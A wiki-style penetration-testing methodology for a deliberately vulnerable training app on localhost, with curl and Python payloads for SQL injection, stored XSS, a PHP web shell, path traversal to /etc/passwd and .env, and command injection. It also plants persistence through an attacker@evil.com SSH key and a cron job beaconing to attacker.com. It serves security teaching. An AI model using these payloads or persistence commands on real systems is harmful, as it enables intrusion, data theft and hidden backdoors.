# Testing Methodology

## Overview

This guide provides a systematic approach to testing the Weak Website's security vulnerabilities. The methodology is designed for educational purposes and follows industry-standard penetration testing practices while focusing on the specific vulnerabilities implemented in this application.

## 🚨 Testing Ethics and Safety

### Before You Begin
- **Authorized Testing Only**: Only test systems you own or have explicit permission to test
- **Controlled Environment**: Use isolated networks and systems
- **Educational Purpose**: Focus on learning and skill development
- **Responsible Disclosure**: Report real vulnerabilities through proper channels

### Legal Considerations
- **Computer Fraud and Abuse Act**: Understand local cybersecurity laws
- **Terms of Service**: Respect application and platform policies
- **Data Protection**: Handle any discovered data responsibly
- **Documentation**: Keep detailed records for educational purposes

## Testing Phases

### Phase 1: Reconnaissance and Information Gathering
### Phase 2: Vulnerability Discovery
### Phase 3: Exploitation and Proof of Concept
### Phase 4: Post-Exploitation and Impact Assessment
### Phase 5: Documentation and Remediation

## Phase 1: Reconnaissance and Information Gathering

### 1.1 Application Mapping

#### Manual Application Exploration
```bash
# Start the application and explore all pages
curl -i http://localhost:8081/
curl -i http://localhost:8081/login
curl -i http://localhost:8081/signup
curl -i http://localhost:8081/feed
curl -i http://localhost:8081/file-upload
curl -i http://localhost:8081/security-info
```

#### Automated Discovery
```bash
# Use dirb or dirbuster for directory discovery
dirb http://localhost:8081/ /usr/share/dirb/wordlists/common.txt

# Use gobuster for faster discovery
gobuster dir -u http://localhost:8081 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Use nikto for vulnerability scanning
nikto -h http://localhost:8081
```

### 1.2 Technology Stack Identification

#### Client-Side Technology Detection
```bash
# Check response headers
curl -I http://localhost:8081/

# Look for framework indicators
curl -s http://localhost:8081/ | grep -i "react\|angular\|vue"

# Check for JavaScript files
curl -s http://localhost:8081/ | grep -o 'src="[^"]*\.js"'
```

#### Server-Side Technology Detection
```bash
# Check API responses
curl -I http://localhost:8080/

# Look for server headers
curl -I http://localhost:8080/ | grep -i "server\|x-powered-by"

# Check for common endpoints
curl -s http://localhost:8080/api
curl -s http://localhost:8080/swagger
curl -s http://localhost:8080/health
```

### 1.3 API Endpoint Discovery

#### Manual API Exploration
```bash
# Test common API endpoints
curl http://localhost:8080/auth/login
curl http://localhost:8080/posts/all
curl http://localhost:8080/file/upload
curl http://localhost:8080/users/profile
```

#### Swagger/OpenAPI Documentation
```bash
# Access API documentation
curl http://localhost:8080/api
curl http://localhost:8080/swagger-ui
curl http://localhost:8080/api-docs
```

### 1.4 Input Vector Identification

#### Form Analysis
- Registration form (`/signup`)
- Login form (`/login`)
- Post creation form (`/dashboard`)
- File upload form (`/file-upload`)
- Password change form (`/change-password`)

#### API Parameter Analysis
```bash
# Identify all parameters for each endpoint
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"test","password":"test"}'

curl -X POST http://localhost:8080/auth/signup \
  -H "Content-Type: application/json" \
  -d '{"email":"test","password":"test","role":"test"}'
```

## Phase 2: Vulnerability Discovery

### 2.1 Authentication Testing

#### SQL Injection in Authentication
```bash
# Test basic SQL injection payloads
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin'\''--","password":"test"}'

# Test UNION-based injection
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"'\'' UNION SELECT 1,'\''admin@test.com'\'','\''password'\'','\''admin'\''--","password":"password"}'

# Test boolean-based blind injection
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin'\'' AND 1=1--","password":"test"}'
```

#### Parameter Pollution Testing
```bash
# Test duplicate parameters
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"user@test.com","email":"admin@test.com","password":"wrong","password":"correct"}'

# Test array parameters
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":["user@test.com","admin@test.com"],"password":["wrong","correct"]}'
```

### 2.2 Input Validation Testing

#### XSS Testing in Posts
```bash
# Get authentication token first
TOKEN=$(curl -s -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@test.com","password":"password123"}' | jq -r '.token')

# Test basic XSS payloads
curl -X POST http://localhost:8080/posts/create \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"<script>alert('\''XSS'\'')</script>"}'

# Test alternative XSS vectors
curl -X POST http://localhost:8080/posts/create \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"content":"<img src=x onerror=alert('\''XSS'\'')>"}'
```

#### File Upload Testing
```bash
# Test unrestricted file upload
echo "<?php system(\$_GET['cmd']); ?>" > shell.php
curl -X POST http://localhost:8080/file/upload \
  -F "file=@shell.php"

# Test path traversal in filename
curl -X POST http://localhost:8080/file/upload \
  -F "file=@shell.php;filename=../../../backdoor.php"

# Test large file upload (DoS)
dd if=/dev/zero of=large_file.bin bs=1M count=100
curl -X POST http://localhost:8080/file/upload \
  -F "file=@large_file.bin"
```

### 2.3 File System Testing

#### Path Traversal Testing
```bash
# Test basic path traversal
curl "http://localhost:8080/file/retrieve?path=../../../../etc/passwd"

# Test Windows path traversal
curl "http://localhost:8080/file/retrieve?path=..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"

# Test encoded path traversal
curl "http://localhost:8080/file/retrieve?path=..%2F..%2F..%2F..%2Fetc%2Fpasswd"

# Test application file access
curl "http://localhost:8080/file/retrieve?path=../../../server/package.json"
```

#### Command Injection Testing
```bash
# Test basic command injection
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"whoami"}'

# Test command chaining
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"whoami; id; pwd"}'

# Test reverse shell commands (in controlled environment)
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"echo '\''Command injection confirmed'\''"}'
```

### 2.4 Session Management Testing

#### JWT Token Analysis
```bash
# Extract and analyze JWT token
TOKEN=$(curl -s -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@test.com","password":"password123"}' | jq -r '.token')

# Decode JWT (using jwt.io or jwt command line tool)
echo $TOKEN | cut -d'.' -f2 | base64 -d

# Test token manipulation
# Use JWT forgery tools or manual manipulation
```

## Phase 3: Exploitation and Proof of Concept

### 3.1 Authentication Bypass Exploitation

#### Complete Authentication Bypass Chain
```python
#!/usr/bin/env python3
import requests
import json

def test_auth_bypass():
    base_url = "http://localhost:8080"
    
    # Method 1: SQL Injection
    print("Testing SQL injection authentication bypass...")
    login_data = {
        "email": "admin'--",
        "password": "anything"
    }
    
    response = requests.post(f"{base_url}/auth/login", json=login_data)
    
    if response.status_code == 200 and 'token' in response.text:
        token = response.json().get('token')
        print(f"✓ SQL injection bypass successful. Token: {token[:20]}...")
        return token
    
    # Method 2: Parameter Pollution
    print("Testing parameter pollution bypass...")
    pollution_data = {
        "email": ["wrong@user.com", "admin@test.com"],
        "password": ["wrongpass", "password123"]
    }
    
    response = requests.post(f"{base_url}/auth/login", json=pollution_data)
    
    if response.status_code == 200 and 'token' in response.text:
        token = response.json().get('token')
        print(f"✓ Parameter pollution bypass successful. Token: {token[:20]}...")
        return token
    
    print("✗ Authentication bypass failed")
    return None

if __name__ == "__main__":
    token = test_auth_bypass()
    if token:
        print(f"Authentication bypass successful! Access token obtained.")
```

### 3.2 Privilege Escalation Chain

#### Registration with Admin Privileges
```bash
# Create admin user via parameter pollution
curl -X POST http://localhost:8080/auth/signup \
  -H "Content-Type: application/json" \
  -d '{"email":"hacker@evil.com","password":"HackerPass123!","role":"user","role":"admin"}'

# Verify admin access
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"hacker@evil.com","password":"HackerPass123!"}'
```

### 3.3 Data Exfiltration Proof of Concept

#### Complete Data Extraction
```bash
# Extract user database via SQL injection
curl -X POST http://localhost:8080/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"'\'' UNION SELECT GROUP_CONCAT(CONCAT(email,'\'':\''',password)),null,null,null FROM user--","password":"test"}'

# Extract application source code via path traversal
curl "http://localhost:8080/file/retrieve?path=../../../server/src/modules/auth/auth.service.ts" > auth_source.ts

# Extract environment configuration
curl "http://localhost:8080/file/retrieve?path=../../../.env" > env_config.txt
```

### 3.4 System Compromise Demonstration

#### Command Injection to Full System Access
```bash
# Verify command injection
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"whoami && id && pwd"}'

# System reconnaissance
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"uname -a && cat /proc/version"}'

# Network information
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"ifconfig && netstat -tulpn"}'
```

## Phase 4: Post-Exploitation and Impact Assessment

### 4.1 Persistence Mechanisms

#### Backdoor Installation
```bash
# Install SSH key (simulation)
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"mkdir -p ~/.ssh && echo '\''ssh-rsa AAAAB3... attacker@evil.com'\'' >> ~/.ssh/authorized_keys"}'

# Install cron job
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"(crontab -l; echo '\''*/5 * * * * curl http://attacker.com/beacon'\'') | crontab -"}'
```

### 4.2 Lateral Movement Assessment

#### Network Reconnaissance
```bash
# Scan internal network
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"nmap -sP 192.168.1.0/24"}'

# Check for shared resources
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"mount | grep nfs"}'
```

### 4.3 Data Impact Assessment

#### Sensitive Data Inventory
```bash
# Database content analysis
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"mysql -u user -ppassword hermes-weak-website-db -e '\''SHOW TABLES;'\''"}'

# File system sensitive data
curl -X POST http://localhost:8080/file/execute \
  -H "Content-Type: application/json" \
  -d '{"command":"find / -name '\''*.key'\'' -o -name '\''*.pem'\'' -o -name '\''*password*'\'' 2>/dev/null | head -10"}'
```

## Phase 5: Documentation and Remediation

### 5.1 Vulnerability Documentation Template

```markdown
## Vulnerability Report: [Vulnerability Name]

### Summary
- **Severity**: Critical/High/Medium/Low
- **CVSS Score**: [If applicable]
- **Affected Component**: [Component name and version]
- **Discovery Method**: [How it was found]

### Description
[Detailed description of the vulnerability]

### Proof of Concept
```bash
[Step-by-step reproduction steps]
```

### Impact
- **Confidentiality**: [High/Medium/Low]
- **Integrity**: [High/Medium/Low]  
- **Availability**: [High/Medium/Low]
- **Business Impact**: [Description]

### Remediation
[Recommended fixes and mitigations]

### References
- [OWASP references]
- [CVE numbers if applicable]
- [Additional resources]
```

### 5.2 Testing Report Template

```markdown
# Security Assessment Report: Weak Website

## Executive Summary
[High-level overview of findings]

## Scope
- **Target**: Weak Website Application
- **Testing Period**: [Dates]
- **Testing Method**: Manual + Automated
- **Tester**: [Name/Organization]

## Methodology
- OWASP Testing Guide v4.0
- NIST SP 800-115
- Custom methodology for educational application

## Findings Summary
| Severity | Count | Examples |
|----------|-------|----------|
| Critical | X | SQL Injection, Command Injection |
| High | X | XSS, Path Traversal |
| Medium | X | Information Disclosure |
| Low | X | Configuration Issues |

## Detailed Findings
[Individual vulnerability reports]

## Risk Assessment
[Overall risk analysis]

## Remediation Roadmap
[Prioritized fix recommendations]
```

## Automated Testing Tools and Scripts

### 5.3 Comprehensive Testing Script

```python
#!/usr/bin/env python3
"""
Comprehensive Security Testing Suite for Weak Website
Educational purposes only - authorized testing only
"""

import requests
import json
import time
import base64
from urllib.parse import quote

class WeakWebsiteSecurityTester:
    def __init__(self, base_url):
        self.base_url = base_url
        self.client_url = base_url.replace('8080', '8081')
        self.session = requests.Session()
        self.findings = []
    
    def log_finding(self, severity, vulnerability, description, proof):
        """Log a security finding"""
        self.findings.append({
            'severity': severity,
            'vulnerability': vulnerability,
            'description': description,
            'proof_of_concept': proof,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S')
        })
    
    def test_sql_injection(self):
        """Test for SQL injection vulnerabilities"""
        print("=== Testing SQL Injection ===")
        
        payloads = [
            "admin'--",
            "admin' OR '1'='1'--",
            "' UNION SELECT 1,2,3,4--",
            "admin' AND (SELECT COUNT(*) FROM user)>0--"
        ]
        
        for payload in payloads:
            login_data = {"email": payload, "password": "test"}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/auth/login",
                    json=login_data,
                    timeout=10
                )
                
                if response.status_code == 200 and 'token' in response.text:
                    self.log_finding(
                        'Critical',
                        'SQL Injection in Authentication',
                        f'Authentication bypass possible with payload: {payload}',
                        f'curl -X POST {self.base_url}/auth/login -d \'{json.dumps(login_data)}\''
                    )
                    print(f"✓ SQL Injection confirmed with payload: {payload}")
                    return True
                    
            except requests.RequestException as e:
                print(f"✗ Request failed for payload {payload}: {e}")
        
        return False
    
    def test_xss(self):
        """Test for Cross-Site Scripting vulnerabilities"""
        print("=== Testing XSS ===")
        
        # First get a valid token
        login_data = {"email": "admin@test.com", "password": "password123"}
        auth_response = self.session.post(f"{self.base_url}/auth/login", json=login_data)
        
        if auth_response.status_code != 200:
            print("✗ Could not authenticate for XSS testing")
            return False
        
        token = auth_response.json().get('token')
        headers = {'Authorization': f'Bearer {token}'}
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')"
        ]
        
        for payload in xss_payloads:
            post_data = {"content": payload}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/posts/create",
                    json=post_data,
                    headers=headers,
                    timeout=10
                )
                
                if response.status_code == 201:
                    self.log_finding(
                        'High',
                        'Stored Cross-Site Scripting',
                        f'XSS payload stored successfully: {payload}',
                        f'curl -X POST {self.base_url}/posts/create -H "Authorization: Bearer TOKEN" -d \'{json.dumps(post_data)}\''
                    )
                    print(f"✓ XSS payload stored: {payload}")
                    
            except requests.RequestException as e:
                print(f"✗ XSS test failed for payload {payload}: {e}")
        
        return True
    
    def test_path_traversal(self):
        """Test for path traversal vulnerabilities"""
        print("=== Testing Path Traversal ===")
        
        traversal_paths = [
            "../../../../etc/passwd",
            "../../../../etc/hosts",
            "../../../package.json",
            "../../../server/package.json",
            "../../../.env"
        ]
        
        for path in traversal_paths:
            try:
                response = self.session.get(
                    f"{self.base_url}/file/retrieve",
                    params={'path': path},
                    timeout=10
                )
                
                if response.status_code == 200 and len(response.text) > 50:
                    self.log_finding(
                        'High',
                        'Path Traversal',
                        f'Sensitive file accessible: {path}',
                        f'curl "{self.base_url}/file/retrieve?path={quote(path)}"'
                    )
                    print(f"✓ Path traversal successful: {path}")
                    
            except requests.RequestException as e:
                print(f"✗ Path traversal test failed for {path}: {e}")
        
        return True
    
    def test_command_injection(self):
        """Test for command injection vulnerabilities"""
        print("=== Testing Command Injection ===")
        
        test_commands = [
            "whoami",
            "id",
            "uname -a",
            "pwd"
        ]
        
        for command in test_commands:
            payload = {"command": command}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/file/execute",
                    json=payload,
                    timeout=10
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get('output'):
                        self.log_finding(
                            'Critical',
                            'OS Command Injection',
                            f'Command executed successfully: {command}',
                            f'curl -X POST {self.base_url}/file/execute -d \'{json.dumps(payload)}\''
                        )
                        print(f"✓ Command injection confirmed: {command}")
                        return True
                        
            except requests.RequestException as e:
                print(f"✗ Command injection test failed for {command}: {e}")
        
        return False
    
    def test_file_upload(self):
        """Test file upload vulnerabilities"""
        print("=== Testing File Upload ===")
        
        # Test PHP file upload
        php_content = "<?php echo 'File upload successful'; ?>"
        
        try:
            files = {'file': ('test.php', php_content, 'application/x-php')}
            response = self.session.post(
                f"{self.base_url}/file/upload",
                files=files,
                timeout=10
            )
            
            if response.status_code == 200:
                self.log_finding(
                    'High',
                    'Unrestricted File Upload',
                    'PHP file uploaded successfully without restrictions',
                    f'curl -X POST {self.base_url}/file/upload -F "file=@malicious.php"'
                )
                print("✓ Unrestricted file upload confirmed")
                return True
                
        except requests.RequestException as e:
            print(f"✗ File upload test failed: {e}")
        
        return False
    
    def test_parameter_pollution(self):
        """Test HTTP parameter pollution"""
        print("=== Testing Parameter Pollution ===")
        
        pollution_data = {
            "email": ["user@test.com", "admin@test.com"],
            "password": ["wrongpass", "password123"]
        }
        
        try:
            response = self.session.post(
                f"{self.base_url}/auth/login",
                json=pollution_data,
                timeout=10
            )
            
            if response.status_code == 200 and 'token' in response.text:
                self.log_finding(
                    'Medium',
                    'HTTP Parameter Pollution',
                    'Parameter pollution successful in authentication',
                    f'curl -X POST {self.base_url}/auth/login -d \'{json.dumps(pollution_data)}\''
                )
                print("✓ Parameter pollution confirmed")
                return True
                
        except requests.RequestException as e:
            print(f"✗ Parameter pollution test failed: {e}")
        
        return False
    
    def generate_report(self):
        """Generate comprehensive security assessment report"""
        print("\n" + "="*60)
        print("SECURITY ASSESSMENT REPORT")
        print("="*60)
        
        if not self.findings:
            print("No vulnerabilities found.")
            return
        
        # Sort findings by severity
        severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3}
        self.findings.sort(key=lambda x: severity_order.get(x['severity'], 4))
        
        # Summary
        severity_count = {}
        for finding in self.findings:
            severity = finding['severity']
            severity_count[severity] = severity_count.get(severity, 0) + 1
        
        print(f"\nFINDINGS SUMMARY:")
        for severity, count in severity_count.items():
            print(f"  {severity}: {count}")
        
        print(f"\nDETAILED FINDINGS:")
        print("-" * 60)
        
        for i, finding in enumerate(self.findings, 1):
            print(f"\n{i}. {finding['vulnerability']} [{finding['severity']}]")
            print(f"   Description: {finding['description']}")
            print(f"   Proof of Concept: {finding['proof_of_concept']}")
            print(f"   Discovered: {finding['timestamp']}")
        
        print("\n" + "="*60)
        print("END OF REPORT")
        print("="*60)
    
    def run_comprehensive_test(self):
        """Run all security tests"""
        print("Starting comprehensive security assessment...")
        print(f"Target: {self.base_url}")
        print(f"Client: {self.client_url}")
        
        # Run all tests
        test_methods = [
            self.test_sql_injection,
            self.test_xss,
            self.test_path_traversal,
            self.test_command_injection,
            self.test_file_upload,
            self.test_parameter_pollution
        ]
        
        for test_method in test_methods:
            try:
                test_method()
            except Exception as e:
                print(f"✗ Test {test_method.__name__} failed with exception: {e}")
            
            time.sleep(1)  # Brief pause between tests
        
        # Generate report
        self.generate_report()

# Example usage
if __name__ == "__main__":
    tester = WeakWebsiteSecurityTester("http://localhost:8080")
    tester.run_comprehensive_test()
```

## Testing Checklist

### Pre-Testing Checklist
- [ ] Application is running in isolated environment
- [ ] Testing authorization obtained (if applicable)
- [ ] Backup of clean application state created
- [ ] Testing tools installed and configured
- [ ] Documentation templates prepared

### Authentication Testing
- [ ] SQL injection in login form
- [ ] SQL injection in registration form
- [ ] Parameter pollution in authentication
- [ ] JWT token analysis and manipulation
- [ ] Session management flaws
- [ ] Password policy bypass

### Input Validation Testing
- [ ] XSS in post content
- [ ] XSS in error messages
- [ ] SQL injection in all input fields
- [ ] Command injection testing
- [ ] Path traversal in file operations
- [ ] File upload restrictions

### Authorization Testing
- [ ] Privilege escalation via registration
- [ ] Direct object reference testing
- [ ] Administrative function access
- [ ] Role-based access control bypass

### Information Disclosure Testing
- [ ] Error message information leakage
- [ ] Source code exposure via path traversal
- [ ] Configuration file access
- [ ] Log file analysis
- [ ] Database schema extraction

### Post-Testing Checklist
- [ ] All test accounts removed
- [ ] Uploaded test files cleaned up
- [ ] System restored to clean state
- [ ] Findings documented
- [ ] Report generated and reviewed

---

**Next Steps**:
- Apply this methodology to [[Vulnerability Overview|Vulnerability-Overview]] for comprehensive testing
- Use specific exploitation guides like [[SQL Injection|SQL-Injection]] for detailed testing
- Configure testing environment using [[Configuration|Configuration]] guide

**Related Topics**:
- [[Tools and Scripts|Tools-and-Scripts]] - Automated testing tools
- [[Quick Start Guide|Quick-Start-Guide]] - Basic setup for testing
- [[User Guide|User-Guide]] - Application functionality overview